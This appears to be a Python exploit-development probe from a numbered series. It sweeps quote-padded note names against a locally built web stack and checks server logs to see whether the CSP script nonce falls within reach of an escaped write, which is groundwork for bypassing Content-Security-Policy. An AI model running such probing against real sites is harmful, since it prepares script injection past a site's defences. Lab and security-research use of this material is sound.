#!/usr/bin/env python3
from __future__ import annotations

import collections
import importlib.util
import json
import re
import time
import urllib.parse
from pathlib import Path


ROOT = Path(__file__).resolve().parent
JSON_OUT = ROOT / "87_raw_nonce_reachability_sweep.json"
TEXT_OUT = ROOT / "87_raw_nonce_reachability_sweep.out"


def load_probe86():
    spec = importlib.util.spec_from_file_location("probe86", ROOT / "86_live_raw_nonce_locator.py")
    if spec is None or spec.loader is None:
        raise RuntimeError("cannot load probe86")
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


probe86 = load_probe86()


def cases() -> list[tuple[str, bytes]]:
    out: list[tuple[str, bytes]] = []
    for q in range(0, 521, 4):
        out.append((f"q{q:03d}", b"'" * q))
    for q in range(0, 519, 8):
        out.append((f"q{q:03d}_len1800", b"'" * q + (0x1800).to_bytes(2, "little")))
    return out


def main() -> int:
    probe86.probe72.ensure_dist_and_image()
    compile_info = probe86.compile_preload()
    probe86.start_stack()
    results = []
    try:
        for idx, (label, name) in enumerate(cases()):
            loc = probe86.create_note(name, f"codex87-{idx}")
            offset = probe86.log_size()
            status, headers, body = probe86.req(loc + "&" + urllib.parse.urlencode({"carry": "C87"}), timeout=6)
            time.sleep(0.03)
            raw = probe86.log_from(offset)
            parsed = probe86.parse(raw)
            csp = headers.get("Content-Security-Policy", "")
            csp_m = re.search(r"script-src 'nonce-([0-9a-f]{32})'", csp)
            csp_nonce = csp_m.group(1) if csp_m else None
            write_end = probe86.escaped_len(name) + 25
            matching = [h for h in parsed["hits"] if h["text"] == csp_nonce]
            reachable_matching = [
                h for h in matching
                if 0 <= h["value_delta"] <= write_end or 0 <= h["block_delta"] <= write_end
            ]
            results.append(
                {
                    "label": label,
                    "name_len": len(name),
                    "escaped_len": probe86.escaped_len(name),
                    "write_end": write_end,
                    "status": status,
                    "error": headers.get("X-Codex-Error"),
                    "body_len": len(body),
                    "normal_nonce": csp_nonce is not None,
                    "csp_nonce": csp_nonce,
                    "folio": parsed["folios"],
                    "matching": matching,
                    "reachable_matching": reachable_matching,
                    "raw_line_count": parsed["raw_line_count"],
                }
            )
    finally:
        probe86.stop_stack()

    reachable = [r for r in results if r["reachable_matching"]]
    missing = [r for r in results if r["status"] == 200 and not r["matching"]]
    failures = [r for r in results if r["status"] != 200]
    out = {
        "compile": compile_info,
        "case_count": len(results),
        "status_counts": dict(collections.Counter(str(r["status"]) for r in results)),
        "reachable_count": len(reachable),
        "missing_current_nonce_hit_count": len(missing),
        "failure_count": len(failures),
        "reachable": reachable,
        "missing_current_nonce_hit": missing[:30],
        "failures": failures[:30],
        "results": results,
    }
    JSON_OUT.write_text(json.dumps(out, indent=2, sort_keys=True))

    closest = []
    for r in results:
        for h in r["matching"]:
            if h["value_delta"] >= 0:
                closest.append((h["value_delta"] - r["write_end"], r["label"], r["write_end"], h["block_delta"], h["value_delta"], h["text"]))
            elif h["block_delta"] >= 0:
                closest.append((h["block_delta"] - r["write_end"], r["label"], r["write_end"], h["block_delta"], h["value_delta"], h["text"]))
    closest.sort()
    lines = [
        "# raw CSP nonce reachability sweep",
        f"case_count={out['case_count']} status_counts={out['status_counts']} reachable_count={len(reachable)} missing_current_nonce_hit_count={len(missing)} failure_count={len(failures)}",
        "closest_positive_current_nonce_gaps=" + json.dumps([
            {
                "gap": gap,
                "label": label,
                "write_end": write_end,
                "block_delta": block_delta,
                "value_delta": value_delta,
                "nonce": nonce,
            }
            for gap, label, write_end, block_delta, value_delta, nonce in closest[:20]
        ]),
    ]
    if reachable:
        lines.append("reachable=" + json.dumps(reachable[:20], sort_keys=True))
    if failures:
        lines.append("failures=" + json.dumps(failures[:20], sort_keys=True))
    TEXT_OUT.write_text("\n".join(lines) + "\n")
    print(TEXT_OUT.read_text())
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
